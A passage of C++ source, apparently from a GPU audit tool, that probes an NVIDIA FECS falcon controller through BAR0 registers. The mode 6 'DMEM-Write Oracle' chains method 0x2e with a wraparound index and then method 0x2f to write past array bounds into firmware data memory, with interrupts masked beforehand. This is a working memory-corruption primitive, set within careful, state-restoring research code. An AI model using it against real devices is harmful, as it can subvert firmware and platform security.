// SPDX-License-Identifier: GPL-2.0-only
// Safe FECS Level-0 method-queue probes (modes 4 and 5).
#include "fecs_common.hpp"

namespace nvgpu_audit {
namespace {

using namespace fecs;

} // namespace

void probeFecsMethodQueue(u64 va_bar0, AppendFn append) {
    char line[320];
    append("\n[FECS Method-Queue Smoke Test (gated, mode 4, BAR0 0x409000)]\n");
    if (va_bar0 == 0) {
        append("  skipped: BAR0 unmapped\n  FECS RESULT: NOT OK (BAR0 unmapped)\n");
        return;
    }

    MemoryInfo mi = {};
    u32 pi = 0;
    const Result qrc = svcQueryMemory(&mi, &pi, va_bar0);
    const bool readable = R_SUCCEEDED(qrc) && ((mi.perm & Perm_R) != 0);
    const bool writable = readable && ((mi.perm & Perm_Rw) == Perm_Rw);
    std::snprintf(line, sizeof(line),
                  "  mode=4 va=0x%016llx query_rc=0x%08x type=%u perm=0x%x readable=%u writable=%u\n",
                  static_cast<unsigned long long>(va_bar0), qrc,
                  mi.type & 0xffu, mi.perm, readable ? 1u : 0u, writable ? 1u : 0u);
    append(line);
    if (!readable) {
        append("  aborting before register access: BAR0 VA not confirmed readable\n"
               "  FECS RESULT: NOT OK (BAR0 VA not readable)\n");
        return;
    }

    Port port = { reinterpret_cast<volatile u32*>(va_bar0), append };
    const u32 cpuctl = port.read(kFecsCpuctl, "FECS CPUCTL");
    const u32 hwcfg = port.read(kFecsHwcfg, "FECS HWCFG");
    const u32 hwcfg2 = port.read(kFecsHwcfg2, "FECS HWCFG2");
    const u32 tracepc = port.read(kFecsTracePc, "FECS TRACEPC");
    const u32 fs = port.read(kFecsFs, "FECS FS");
    const u32 sctl = port.read(kFecsSctl, "FECS SCTL");
    const u32 imem_plm = port.read(kFecsImemPlm, "FECS IMEM_PRIV_LEVEL_MASK");
    const u32 dmem_plm = port.read(kFecsDmemPlm, "FECS DMEM_PRIV_LEVEL_MASK");
    const u32 hostint_before = port.read(kFecsHostIntStatus, "FECS HOST_INT_STATUS initial");
    const u32 hostint_enable = port.read(kFecsHostIntEnable, "FECS HOST_INT_ENABLE");
    const u32 mailbox_old = port.read(kFecsMailbox0, "FECS MAILBOX0 initial");
    const u32 aux860_before = port.read(kFecsTrace860, "FECS +0x860 initial");

    const u32 imem_blocks = hwcfg & 0x1ffu;
    const u32 dmem_blocks = (hwcfg >> 9) & 0x1ffu;
    const u32 dmem_bytes = dmem_blocks << 8;
    const u32 num_gpcs = fs & 0x1fu;
    const bool halted = (cpuctl & (1u << 4)) != 0;
    const bool fs_ok = (num_gpcs >= 1u && num_gpcs <= 3u);
    const bool fatal = (hwcfg == 0xffffffffu || hwcfg == 0);
    const bool geometry_ok = !fatal && dmem_bytes >= (kScratchAddr + 4u);
    const bool preflight_ok = !fatal && geometry_ok && fs_ok && !halted && writable;

    std::snprintf(line, sizeof(line),
                  "  cpuctl=0x%08x halted=%u hwcfg=0x%08x hwcfg2=0x%08x imem_blocks=0x%x dmem_bytes=0x%x\n"
                  "  fs=0x%08x available_gpcs=%u sctl=0x%08x imem_plm=0x%08x dmem_plm=0x%08x\n"
                  "  tracepc=0x%08x host_int_enable=0x%08x host_int_status=0x%08x\n"
                  "  mailbox0=0x%08x aux +0x860=0x%08x\n",
                  cpuctl, halted ? 1u : 0u, hwcfg, hwcfg2, imem_blocks, dmem_bytes,
                  fs, num_gpcs, sctl, imem_plm, dmem_plm,
                  tracepc, hostint_enable, hostint_before,
                  mailbox_old, aux860_before);
    append(line);

    bool mailbox_prepared = false;
    bool method_attempted = false;
    bool method_ok = false;
    bool mailbox_restored = false;

    if (!preflight_ok) {
        append("  method test skipped: prerequisite failed (writable/hwcfg/geometry/fs/halted)\n");
    } else {
        // Method 0x15 resolves directly to 0x3300: a pure ping that writes 1 to
        // CTXSW_MAILBOX(0) (+0x409800) and touches no DMEM/GR state.
        port.write(kFecsMailbox0, 0u, "MAILBOX0 clear for method result");
        const u32 mb0 = port.read(kFecsMailbox0, "MAILBOX0 readback after clear");
        if (mb0 != 0u) {
            append("  mailbox0 did not accept 0; METHOD_PUSH not issued\n");
        } else {
            mailbox_prepared = true;
            method_attempted = true;
            port.write(kFecsMethodData, 0u, "METHOD_DATA arg=0 for ping");
            port.write(kFecsMethodPush, kMethodIdPing, "METHOD_PUSH method 0x15 ping");

            u32 got = 0;
            u32 tries = 0;
            method_ok = pollMailbox(port, 1u, &got, &tries);
            const u32 aux860_after = port.read(kFecsTrace860, "FECS +0x860 after method");
            std::snprintf(line, sizeof(line),
                          "  method 0x15 ping mailbox poll: tries=%u/%u MAILBOX0=0x%08x expected=0x00000001 %s\n"
                          "  aux +0x860 after=0x%08x (before=0x%08x)\n",
                          tries, kPollTries, got, method_ok ? "OK" : "TIMEOUT",
                          aux860_after, aux860_before);
            append(line);

            port.write(kFecsMailbox0, mailbox_old, "MAILBOX0 restore initial value");
            const u32 mb_rb = port.read(kFecsMailbox0, "MAILBOX0 restore readback");
            mailbox_restored = (mb_rb == mailbox_old);
            std::snprintf(line, sizeof(line),
                          "  mailbox0 restore: expected=0x%08x got=0x%08x %s\n",
                          mailbox_old, mb_rb, mailbox_restored ? "OK" : "MISMATCH");
            append(line);
        }
    }

    const u32 hostint_final = port.read(kFecsHostIntStatus, "FECS HOST_INT_STATUS final");
    const bool hostint_unchanged = (hostint_final == hostint_before);
    if (!hostint_unchanged) {
        std::snprintf(line, sizeof(line),
                      "  WARNING: host_int_status changed 0x%08x -> 0x%08x (no clear performed)\n",
                      hostint_before, hostint_final);
        append(line);
    }

    const bool overall_ok = preflight_ok && mailbox_prepared && method_attempted &&
                            method_ok && mailbox_restored && hostint_unchanged;
    std::snprintf(line, sizeof(line),
                  "  [FECS SUMMARY mode=4]\n"
                  "    preflight=%s\n"
                  "    method_0x15_ping=%s\n"
                  "    mailbox_restore=%s\n"
                  "    host_int_status_unchanged=%s\n"
                  "  FECS RESULT: %s\n",
                  preflight_ok ? "OK" : "FAIL",
                  checkWord(method_attempted, method_ok),
                  checkWord(mailbox_prepared, mailbox_restored),
                  hostint_unchanged ? "OK" : "FAIL",
                  overall_ok ? "OK" : "NOT OK");
    append(line);
}

void probeFecsMethodErrorPath(u64 va_bar0, AppendFn append) {
    char line[320];
    append("\n[FECS Method 0x2e Error-Path Test (gated, mode 5, BAR0 0x409000)]\n");
    if (va_bar0 == 0) {
        append("  skipped: BAR0 unmapped\n  FECS RESULT: NOT OK (BAR0 unmapped)\n");
        return;
    }

    MemoryInfo mi = {};
    u32 pi = 0;
    const Result qrc = svcQueryMemory(&mi, &pi, va_bar0);
    const bool readable = R_SUCCEEDED(qrc) && ((mi.perm & Perm_R) != 0);
    const bool writable = readable && ((mi.perm & Perm_Rw) == Perm_Rw);
    std::snprintf(line, sizeof(line),
                  "  mode=5 va=0x%016llx query_rc=0x%08x type=%u perm=0x%x readable=%u writable=%u\n",
                  static_cast<unsigned long long>(va_bar0), qrc,
                  mi.type & 0xffu, mi.perm, readable ? 1u : 0u, writable ? 1u : 0u);
    append(line);
    if (!readable) {
        append("  aborting before register access: BAR0 VA not confirmed readable\n"
               "  FECS RESULT: NOT OK (BAR0 VA not readable)\n");
        return;
    }

    Port port = { reinterpret_cast<volatile u32*>(va_bar0), append };
    const u32 cpuctl = port.read(kFecsCpuctl, "FECS CPUCTL");
    const u32 hwcfg = port.read(kFecsHwcfg, "FECS HWCFG");
    const u32 fs = port.read(kFecsFs, "FECS FS");
    const u32 sctl = port.read(kFecsSctl, "FECS SCTL");
    const u32 imem_plm = port.read(kFecsImemPlm, "FECS IMEM_PRIV_LEVEL_MASK");
    const u32 dmem_plm = port.read(kFecsDmemPlm, "FECS DMEM_PRIV_LEVEL_MASK");
    const u32 hostint_before = port.read(kFecsHostIntStatus, "FECS HOST_INT_STATUS initial");
    const u32 hostint_enable = port.read(kFecsHostIntEnable, "FECS HOST_INT_ENABLE initial");
    const u32 mailbox0_old = port.read(kFecsMailbox0, "FECS MAILBOX0 initial");
    const u32 mailbox6_old = port.read(kFecsMailbox6, "FECS MAILBOX6 initial");

    const u32 dmem_bytes = ((hwcfg >> 9) & 0x1ffu) << 8;
    const u32 num_gpcs = fs & 0x1fu;
    const bool halted = (cpuctl & (1u << 4)) != 0;
    const bool fs_ok = (num_gpcs >= 1u && num_gpcs <= 3u);
    const bool fatal = (hwcfg == 0xffffffffu || hwcfg == 0);
    const bool geometry_ok = !fatal && dmem_bytes >= (kScratchAddr + 4u);
    const bool preflight_ok = !fatal && geometry_ok && fs_ok && !halted && writable;

    std::snprintf(line, sizeof(line),
                  "  cpuctl=0x%08x halted=%u hwcfg=0x%08x dmem_bytes=0x%x fs=0x%08x gpcs=%u fs_ok=%u\n"
                  "  sctl=0x%08x imem_plm=0x%08x dmem_plm=0x%08x\n"
                  "  host_int_enable=0x%08x host_int_status=0x%08x mailbox0=0x%08x mailbox6=0x%08x\n",
                  cpuctl, halted ? 1u : 0u, hwcfg, dmem_bytes, fs, num_gpcs, fs_ok ? 1u : 0u,
                  sctl, imem_plm, dmem_plm,
                  hostint_enable, hostint_before, mailbox0_old, mailbox6_old);
    append(line);

    bool enable_written = false;
    bool int_masked = false;
    bool set_clear_ok = false;
    bool method_attempted = false;
    bool error_seen = false;
    bool error_cleared = false;
    bool ping_ok = false;
    bool index_reset_ok = false;
    bool enable_restored = false;
    bool mailbox_restored = false;
    bool status_clean = false;

    if (preflight_ok && hostint_before == 0u) {
        // Mask FECS host interrupts so nvservices does not service our deliberate
        // 0x2e error interrupt, then validate SET/STATUS/CLEAR with no method.
        // Bits 21/22 of HOST_INT_ENABLE are hardwired to 1 on GA10F; accept the
        // readback as long as every writable bit (including bit0) is cleared.
        enable_written = true;
        port.write(kFecsHostIntEnable, 0u, "HOST_INT_ENABLE mask (0)");
        const u32 en_rb = port.read(kFecsHostIntEnable, "HOST_INT_ENABLE readback");
        int_masked = ((en_rb & kFecsHostEnableWritableMask) == 0u);
        std::snprintf(line, sizeof(line),
                      "  interrupt mask: readback=0x%08x writable_mask=0x%08x %s\n",
                      en_rb, kFecsHostEnableWritableMask, int_masked ? "OK" : "FAIL");
        append(line);
        if (!int_masked) {
            append("  writable interrupt-enable bits did not clear; aborting before method 0x2e\n");
            port.write(kFecsHostIntEnable, hostint_enable, "HOST_INT_ENABLE restore initial");
            enable_restored = (port.read(kFecsHostIntEnable, "HOST_INT_ENABLE restore readback") == hostint_enable);
        } else {
            port.write(kFecsHostIntSet, 1u, "HOST_INT_SET bit0 (pre-test)");
            const u32 st_set = port.read(kFecsHostIntStatus, "HOST_INT_STATUS after SET pre-test");
            port.write(kFecsHostIntClear, st_set, "HOST_INT_CLEAR pre-test status");
            const u32 st_clr = port.read(kFecsHostIntStatus, "HOST_INT_STATUS after CLEAR pre-test");
            set_clear_ok = ((st_set & 1u) != 0u && st_clr == 0u);
            std::snprintf(line, sizeof(line),
                          "  host_int pre-test: set_status=0x%08x clear_readback=0x%08x %s\n",
                          st_set, st_clr, set_clear_ok ? "OK" : "FAIL");
            append(line);

            if (set_clear_ok) {
                // Push 0x2e with nonzero arg=1: FECS stores D[0xe4c]=1 then enters
                // 0x7383 error path (mailbox6=0x5f, HOST_INT_SET bit0) and waits
                // for HOST_INT_STATUS bit0 to clear.
                port.write(kFecsMailbox0, 0u, "MAILBOX0 clear for 0x2e");
                const u32 mb0 = port.read(kFecsMailbox0, "MAILBOX0 readback before 0x2e");
                if (mb0 == 0u) {
                    method_attempted = true;
                    port.write(kFecsMethodData, 1u, "METHOD_DATA index=1");
                    port.write(kFecsMethodPush, kMethodIdStoreIndex, "METHOD_PUSH method 0x2e");
                    u32 st = 0;
                    u32 tries = 0;
                    for (tries = 1; tries <= kPollTries; tries++) {
                        st = port.readRaw(kFecsHostIntStatus);
                        if ((st & 1u) != 0u) {
                            error_seen = true;
                            break;
                        }
                        svcSleepThread(1000000ULL);
                    }
                    std::snprintf(line, sizeof(line),
                                  "  method 0x2e error status poll: tries=%u/%u HOST_INT_STATUS=0x%08x %s\n",
                                  tries, kPollTries, st, error_seen ? "OK" : "TIMEOUT");
                    append(line);

                    if (error_seen) {
                        port.write(kFecsHostIntClear, st, "HOST_INT_CLEAR 0x2e error status");
                        for (u32 i = 1; i <= kPollTries; i++) {
                            st = port.readRaw(kFecsHostIntStatus);
                            if ((st & 1u) == 0u) {
                                error_cleared = true;
                                break;
                            }
                            svcSleepThread(1000000ULL);
                        }
                        std::snprintf(line, sizeof(line),
                                      "  method 0x2e error clear: HOST_INT_STATUS=0x%08x %s\n",
                                      st, error_cleared ? "OK" : "FAIL");
                        append(line);
                        if (error_cleared)
                            svcSleepThread(1000000ULL);
                    }

                    // Do not restore interrupts while bit0 is still asserted.
                    if (!error_seen || error_cleared) {
                        port.write(kFecsHostIntEnable, hostint_enable, "HOST_INT_ENABLE restore initial");
                        const u32 en_rb2 = port.read(kFecsHostIntEnable, "HOST_INT_ENABLE restore readback");
                        enable_restored = (en_rb2 == hostint_enable);
                    }

                    const u32 mb6_after = port.read(kFecsMailbox6, "FECS MAILBOX6 after 0x2e");
                    std::snprintf(line, sizeof(line),
                                  "  mailbox6 after 0x2e: 0x%08x (initial 0x%08x)\n",
                                  mb6_after, mailbox6_old);
                    append(line);

                    // Verify FECS is back in its service loop with a ping.
                    port.write(kFecsMailbox0, 0u, "MAILBOX0 clear for post-error ping");
                    if (port.readRaw(kFecsMailbox0) == 0u) {
                        port.write(kFecsMethodData, 0u, "METHOD_DATA arg=0 for post-error ping");
                        port.write(kFecsMethodPush, kMethodIdPing, "METHOD_PUSH method 0x15 ping");
                        u32 got = 0;
                        u32 tries2 = 0;
                        ping_ok = pollMailbox(port, 1u, &got, &tries2);
                        std::snprintf(line, sizeof(line),
                                      "  post-error ping: tries=%u/%u MAILBOX0=0x%08x %s\n",
                                      tries2, kPollTries, got, ping_ok ? "OK" : "TIMEOUT");
                        append(line);
                    }

                    // Restore D[0xe4c] to zero using method 0x2e arg=0 (success path).
                    port.write(kFecsMailbox0, 0u, "MAILBOX0 clear for index reset");
                    if (port.readRaw(kFecsMailbox0) == 0u) {
                        port.write(kFecsMethodData, 0u, "METHOD_DATA arg=0 for D[0xe4c] reset");
                        port.write(kFecsMethodPush, kMethodIdStoreIndex, "METHOD_PUSH method 0x2e arg=0");
                        u32 got = 0;
                        u32 tries3 = 0;
                        index_reset_ok = pollMailbox(port, 1u, &got, &tries3);
                        std::snprintf(line, sizeof(line),
                                      "  index reset via 0x2e arg=0: tries=%u/%u MAILBOX0=0x%08x %s\n",
                                      tries3, kPollTries, got, index_reset_ok ? "OK" : "TIMEOUT");
                        append(line);
                    }

                    port.write(kFecsMailbox6, mailbox6_old, "MAILBOX6 restore initial value");
                    const u32 mb6_rb = port.read(kFecsMailbox6, "MAILBOX6 restore readback");
                    port.write(kFecsMailbox0, mailbox0_old, "MAILBOX0 restore initial value");
                    const u32 mb0_rb = port.read(kFecsMailbox0, "MAILBOX0 restore readback");
                    mailbox_restored = (mb6_rb == mailbox6_old && mb0_rb == mailbox0_old);
                    std::snprintf(line, sizeof(line),
                                  "  mailbox restore: mailbox6=0x%08x (want 0x%08x) mailbox0=0x%08x (want 0x%08x) %s\n",
                                  mb6_rb, mailbox6_old, mb0_rb, mailbox0_old,
                                  mailbox_restored ? "OK" : "MISMATCH");
                    append(line);
                }
            } else {
                port.write(kFecsHostIntEnable, hostint_enable, "HOST_INT_ENABLE restore initial");
                enable_restored = (port.read(kFecsHostIntEnable, "HOST_INT_ENABLE restore readback") == hostint_enable);
            }
        }
    } else if (!preflight_ok) {
        append("  method 0x2e test skipped: prerequisite failed\n");
    } else {
        append("  method 0x2e test skipped: HOST_INT_STATUS initially nonzero\n");
    }

    if (enable_written && !enable_restored) {
        port.write(kFecsHostIntEnable, hostint_enable, "HOST_INT_ENABLE restore (final attempt)");
        enable_restored = (port.read(kFecsHostIntEnable, "HOST_INT_ENABLE restore readback") == hostint_enable);
    }
    const u32 hostint_final = port.read(kFecsHostIntStatus, "FECS HOST_INT_STATUS final");
    status_clean = (hostint_final == hostint_before);

    const bool overall_ok = preflight_ok && int_masked && set_clear_ok &&
                            method_attempted && error_seen && error_cleared &&
                            enable_restored && ping_ok && index_reset_ok &&
                            mailbox_restored && status_clean;
    std::snprintf(line, sizeof(line),
                  "  [FECS SUMMARY mode=5]\n"
                  "    preflight=%s\n"
                  "    host_int_mask=%s\n"
                  "    host_int_set_clear=%s\n"
                  "    method_0x2e_error=%s\n"
                  "    host_int_enable_restore=%s\n"
                  "    fecs_ping=%s\n"
                  "    index_reset=%s\n"
                  "    mailbox_restore=%s\n"
                  "    host_int_status_clean=%s\n"
                  "  FECS RESULT: %s\n",
                  preflight_ok ? "OK" : "FAIL",
                  int_masked ? "OK" : "FAIL",
                  set_clear_ok ? "OK" : "FAIL",
                  checkWord(method_attempted, error_seen && error_cleared),
                  checkWord(enable_written, enable_restored),
                  checkWord(method_attempted, ping_ok),
                  checkWord(method_attempted, index_reset_ok),
                  checkWord(method_attempted, mailbox_restored),
                  status_clean ? "OK" : "FAIL",
                  overall_ok ? "OK" : "NOT OK");
    append(line);
}

void probeFecsMethodDmemWrite(u64 va_bar0, AppendFn append) {
    char line[640];
    append("\n[FECS Method 0x2f DMEM-Write Oracle (gated, mode 6, BAR0 0x409000)]\n");
    if (va_bar0 == 0) {
        append("  skipped: BAR0 unmapped\n  FECS RESULT: NOT OK (BAR0 unmapped)\n");
        return;
    }

    MemoryInfo mi = {};
    u32 pi = 0;
    const Result qrc = svcQueryMemory(&mi, &pi, va_bar0);
    const bool readable = R_SUCCEEDED(qrc) && ((mi.perm & Perm_R) != 0);
    const bool writable = readable && ((mi.perm & Perm_Rw) == Perm_Rw);
    std::snprintf(line, sizeof(line),
                  "  mode=6 va=0x%016llx query_rc=0x%08x type=%u perm=0x%x readable=%u writable=%u\n",
                  static_cast<unsigned long long>(va_bar0), qrc,
                  mi.type & 0xffu, mi.perm, readable ? 1u : 0u, writable ? 1u : 0u);
    append(line);
    if (!readable) {
        append("  aborting before register access: BAR0 VA not confirmed readable\n"
               "  FECS RESULT: NOT OK (BAR0 VA not readable)\n");
        return;
    }

    Port port = { reinterpret_cast<volatile u32*>(va_bar0), append };
    const u32 cpuctl = port.read(kFecsCpuctl, "FECS CPUCTL");
    const u32 hwcfg = port.read(kFecsHwcfg, "FECS HWCFG");
    const u32 fs = port.read(kFecsFs, "FECS FS");
    const u32 sctl = port.read(kFecsSctl, "FECS SCTL");
    const u32 imem_plm = port.read(kFecsImemPlm, "FECS IMEM_PRIV_LEVEL_MASK");
    const u32 dmem_plm = port.read(kFecsDmemPlm, "FECS DMEM_PRIV_LEVEL_MASK");
    const u32 hostint_before = port.read(kFecsHostIntStatus, "FECS HOST_INT_STATUS initial");
    const u32 hostint_enable = port.read(kFecsHostIntEnable, "FECS HOST_INT_ENABLE initial");
    const u32 mailbox0_old = port.read(kFecsMailbox0, "FECS MAILBOX0 initial");
    const u32 mailbox2_old = port.read(kFecsMailbox2, "FECS MAILBOX2 initial");
    const u32 mailbox6_old = port.read(kFecsMailbox6, "FECS MAILBOX6 initial");

    const u32 dmem_bytes = ((hwcfg >> 9) & 0x1ffu) << 8;
    const u32 num_gpcs = fs & 0x1fu;
    const bool halted = (cpuctl & (1u << 4)) != 0;
    const bool fs_ok = (num_gpcs >= 1u && num_gpcs <= 3u);
    const bool fatal = (hwcfg == 0xffffffffu || hwcfg == 0);
    const bool geometry_ok = !fatal && dmem_bytes >= (kScratchAddr + 4u);
    const bool preflight_ok = !fatal && geometry_ok && fs_ok && !halted && writable;

    std::snprintf(line, sizeof(line),
                  "  cpuctl=0x%08x halted=%u hwcfg=0x%08x dmem_bytes=0x%x fs=0x%08x gpcs=%u fs_ok=%u\n"
                  "  sctl=0x%08x imem_plm=0x%08x dmem_plm=0x%08x\n"
                  "  host_int_enable=0x%08x host_int_status=0x%08x mailbox0=0x%08x mailbox2=0x%08x mailbox6=0x%08x\n",
                  cpuctl, halted ? 1u : 0u, hwcfg, dmem_bytes, fs, num_gpcs, fs_ok ? 1u : 0u,
                  sctl, imem_plm, dmem_plm,
                  hostint_enable, hostint_before, mailbox0_old, mailbox2_old, mailbox6_old);
    append(line);

    bool enable_written = false;
    bool int_masked = false;
    bool set_clear_ok = false;
    bool oracle_orig_read = false;
    bool oracle_domain_ok = false;
    bool oracle_selftest = false;
    bool index_set = false;
    bool write_issue = false;
    bool write_readback = false;
    bool restore_ok = false;
    bool index_reset_ok = false;
    bool ping_ok = false;
    bool enable_restored = false;
    bool mailbox_restored = false;
    bool status_clean = false;
    bool mailbox_touched = false;
    u32 orig_d84 = 0;

    if (preflight_ok && hostint_before == 0u) {
        enable_written = true;
        port.write(kFecsHostIntEnable, 0u, "HOST_INT_ENABLE mask (0)");
        const u32 en_rb = port.read(kFecsHostIntEnable, "HOST_INT_ENABLE readback");
        int_masked = ((en_rb & kFecsHostEnableWritableMask) == 0u);
        std::snprintf(line, sizeof(line),
                      "  interrupt mask: readback=0x%08x writable_mask=0x%08x %s\n",
                      en_rb, kFecsHostEnableWritableMask, int_masked ? "OK" : "FAIL");
        append(line);
        if (!int_masked) {
            append("  writable interrupt-enable bits did not clear; aborting before methods\n");
            port.write(kFecsHostIntEnable, hostint_enable, "HOST_INT_ENABLE restore initial");
            enable_restored =
                (port.read(kFecsHostIntEnable, "HOST_INT_ENABLE restore readback") == hostint_enable);
        } else {
            port.write(kFecsHostIntSet, 1u, "HOST_INT_SET bit0 (pre-test)");
            const u32 st_set = port.read(kFecsHostIntStatus, "HOST_INT_STATUS after SET pre-test");
            port.write(kFecsHostIntClear, st_set, "HOST_INT_CLEAR pre-test status");
            const u32 st_clr = port.read(kFecsHostIntStatus, "HOST_INT_STATUS after CLEAR pre-test");
            set_clear_ok = ((st_set & 1u) != 0u && st_clr == 0u);
            std::snprintf(line, sizeof(line),
                          "  host_int pre-test: set_status=0x%08x clear_readback=0x%08x %s\n",
                          st_set, st_clr, set_clear_ok ? "OK" : "FAIL");
            append(line);

            if (set_clear_ok) {
                // Oracle self-test: read D[0xd84] via 0x8b -> mailbox2, toggle 1/0
                // via 0x8a, and verify both readbacks before testing 0x2f.
                mailbox_touched = true;
                port.write(kFecsMailbox2, kMailboxSentinel, "MAILBOX2 sentinel for 0x8b orig read");
                port.write(kFecsMethodData, 0u, "METHOD_DATA arg=0 for 0x8b orig read");
                port.write(kFecsMethodPush, kMethodIdFlagRead, "METHOD_PUSH method 0x8b read D[0xd84]");
                u32 got = 0;
                u32 tries = 0;
                oracle_orig_read = pollRegChanged(port, kFecsMailbox2, kMailboxSentinel, &got, &tries);
                if (oracle_orig_read)
                    orig_d84 = got;
                std::snprintf(line, sizeof(line),
                              "  oracle orig D[0xd84]: tries=%u/%u MAILBOX2=0x%08x %s\n",
                              tries, kPollTries, got, oracle_orig_read ? "OK" : "TIMEOUT");
                append(line);
                oracle_domain_ok = oracle_orig_read && (orig_d84 <= 1u);
                if (oracle_orig_read && !oracle_domain_ok) {
                    std::snprintf(line, sizeof(line),
                                  "  initial D[0xd84]=0x%08x exceeds 0x8a flag domain 0/1; skipping 0x2f test\n",
                                  orig_d84);
                    append(line);
                }

                if (oracle_domain_ok) {
                    port.write(kFecsMethodData, 1u, "METHOD_DATA arg=1 for 0x8a set flag");
                    port.write(kFecsMethodPush, kMethodIdFlagWrite,
                               "METHOD_PUSH method 0x8a set D[0xd84]=1");
                    svcSleepThread(1000000ULL);
                    port.write(kFecsMailbox2, kMailboxSentinel, "MAILBOX2 sentinel for 0x8b read 1");
                    port.write(kFecsMethodData, 0u, "METHOD_DATA arg=0 for 0x8b read 1");
                    port.write(kFecsMethodPush, kMethodIdFlagRead,
                               "METHOD_PUSH method 0x8b read D[0xd84]");
                    u32 v1 = 0, t1 = 0;
                    const bool st1 = pollReg(port, kFecsMailbox2, 1u, &v1, &t1);

                    port.write(kFecsMethodData, 0u, "METHOD_DATA arg=0 for 0x8a clear flag");
                    port.write(kFecsMethodPush, kMethodIdFlagWrite,
                               "METHOD_PUSH method 0x8a set D[0xd84]=0");
                    svcSleepThread(1000000ULL);
                    port.write(kFecsMailbox2, kMailboxSentinel, "MAILBOX2 sentinel for 0x8b read 0");
                    port.write(kFecsMethodData, 0u, "METHOD_DATA arg=0 for 0x8b read 0");
                    port.write(kFecsMethodPush, kMethodIdFlagRead,
                               "METHOD_PUSH method 0x8b read D[0xd84]");
                    u32 v0 = 0, t0 = 0;
                    const bool st0 = pollReg(port, kFecsMailbox2, 0u, &v0, &t0);
                    oracle_selftest = st1 && st0;
                    std::snprintf(line, sizeof(line),
                                  "  oracle self-test 0x8a/0x8b: set1(tries=%u val=0x%08x)=%s set0(tries=%u val=0x%08x)=%s\n",
                                  t1, v1, st1 ? "OK" : "TIMEOUT", t0, v0, st0 ? "OK" : "TIMEOUT");
                    append(line);
                }

                if (oracle_selftest) {
                    // Method 0x2e with nonzero arg sets D[0xe4c]=arg and enters the
                    // known error path; arg 0x3fffffcf makes method 0x2f address
                    // D[0xe48 + 0x3fffffcf*4] == D[0xd84] after 32-bit wrap.
                    port.write(kFecsMailbox0, 0u, "MAILBOX0 clear for 0x2e index set");
                    if (port.readRaw(kFecsMailbox0) == 0u) {
                        port.write(kFecsMethodData, kOracleWrapIndex,
                                   "METHOD_DATA index=0x3fffffcf");
                        port.write(kFecsMethodPush, kMethodIdStoreIndex,
                                   "METHOD_PUSH method 0x2e index=0x3fffffcf");
                        u32 st = 0, st_tries = 0;
                        bool error_seen = false;
                        for (st_tries = 1; st_tries <= kPollTries; st_tries++) {
                            st = port.readRaw(kFecsHostIntStatus);
                            if ((st & 1u) != 0u) {
                                error_seen = true;
                                break;
                            }
                            svcSleepThread(1000000ULL);
                        }
                        std::snprintf(line, sizeof(line),
                                      "  method 0x2e index error poll: tries=%u/%u HOST_INT_STATUS=0x%08x %s\n",
                                      st_tries, kPollTries, st, error_seen ? "OK" : "TIMEOUT");
                        append(line);
                        if (error_seen) {
                            port.write(kFecsHostIntClear, st, "HOST_INT_CLEAR 0x2e index status");
                            bool cleared = false;
                            for (u32 i = 1; i <= kPollTries; i++) {
                                st = port.readRaw(kFecsHostIntStatus);
                                if ((st & 1u) == 0u) {
                                    cleared = true;
                                    break;
                                }
                                svcSleepThread(1000000ULL);
                            }
                            index_set = cleared;
                            std::snprintf(line, sizeof(line),
                                          "  method 0x2e index clear: HOST_INT_STATUS=0x%08x %s\n",
                                          st, cleared ? "OK" : "FAIL");
                            append(line);
                            if (cleared)
                                svcSleepThread(1000000ULL);
                        }
                    }
                }

                if (index_set) {
                    // Read mailbox6 after the error path, then issue method 0x2f
                    // with the probe pattern.
                    const u32 mb6_after = port.read(kFecsMailbox6, "FECS MAILBOX6 after 0x2e");
                    std::snprintf(line, sizeof(line),
                                  "  mailbox6 after 0x2e: 0x%08x (expected 0x0000005f)\n", mb6_after);
                    append(line);

                    port.write(kFecsMailbox0, 0u, "MAILBOX0 clear for 0x2f write");
                    if (port.readRaw(kFecsMailbox0) == 0u) {
                        write_issue = true;
                        port.write(kFecsMethodData, kOraclePattern,
                                   "METHOD_DATA pattern=0x12345678");
                        port.write(kFecsMethodPush, kMethodIdWrite,
                                   "METHOD_PUSH method 0x2f write D[0xd84]");
                        u32 got = 0, tries = 0;
                        const bool issued =
                            pollMailbox(port, 1u, &got, &tries);
                        std::snprintf(line, sizeof(line),
                                      "  method 0x2f issue: tries=%u/%u MAILBOX0=0x%08x %s\n",
                                      tries, kPollTries, got, issued ? "OK" : "TIMEOUT");
                        append(line);
                        if (issued) {
                            port.write(kFecsMailbox2, kMailboxSentinel,
                                       "MAILBOX2 sentinel for 0x8b write readback");
                            port.write(kFecsMethodData, 0u,
                                       "METHOD_DATA arg=0 for 0x8b write readback");
                            port.write(kFecsMethodPush, kMethodIdFlagRead,
                                       "METHOD_PUSH method 0x8b readback D[0xd84]");
                            u32 rb = 0, rb_tries = 0;
                            write_readback =
                                pollReg(port, kFecsMailbox2, kOraclePattern, &rb, &rb_tries);
                            std::snprintf(line, sizeof(line),
                                          "  oracle readback: tries=%u/%u MAILBOX2=0x%08x expected=0x%08x %s\n",
                                          rb_tries, kPollTries, rb, kOraclePattern,
                                          write_readback ? "OK" : "TIMEOUT/MISMATCH");
                            append(line);
                        }
                    }
                }

                if (oracle_domain_ok) {
                    // Restore D[0xd84] through method 0x8a (orig is 0 or 1).
                    port.write(kFecsMethodData, orig_d84,
                               "METHOD_DATA orig for 0x8a restore");
                    port.write(kFecsMethodPush, kMethodIdFlagWrite,
                               "METHOD_PUSH method 0x8a restore D[0xd84]");
                    svcSleepThread(1000000ULL);
                    port.write(kFecsMailbox2, kMailboxSentinel,
                               "MAILBOX2 sentinel for 0x8b restore verify");
                    port.write(kFecsMethodData, 0u,
                               "METHOD_DATA arg=0 for 0x8b restore verify");
                    port.write(kFecsMethodPush, kMethodIdFlagRead,
                               "METHOD_PUSH method 0x8b restore verify");
                    u32 rb = 0, rb_tries = 0;
                    restore_ok = pollReg(port, kFecsMailbox2, orig_d84, &rb, &rb_tries);
                    std::snprintf(line, sizeof(line),
                                  "  D[0xd84] restore via 0x8a: tries=%u/%u MAILBOX2=0x%08x expected=0x%08x %s\n",
                                  rb_tries, kPollTries, rb, orig_d84,
                                  restore_ok ? "OK" : "TIMEOUT/MISMATCH");
                    append(line);
                }

                if (index_set) {
                    // Reset D[0xe4c] to 0 via method 0x2e arg=0 (success path).
                    port.write(kFecsMailbox0, 0u, "MAILBOX0 clear for index reset");
                    if (port.readRaw(kFecsMailbox0) == 0u) {
                        port.write(kFecsMethodData, 0u,
                                   "METHOD_DATA arg=0 for D[0xe4c] reset");
                        port.write(kFecsMethodPush, kMethodIdStoreIndex,
                                   "METHOD_PUSH method 0x2e arg=0");
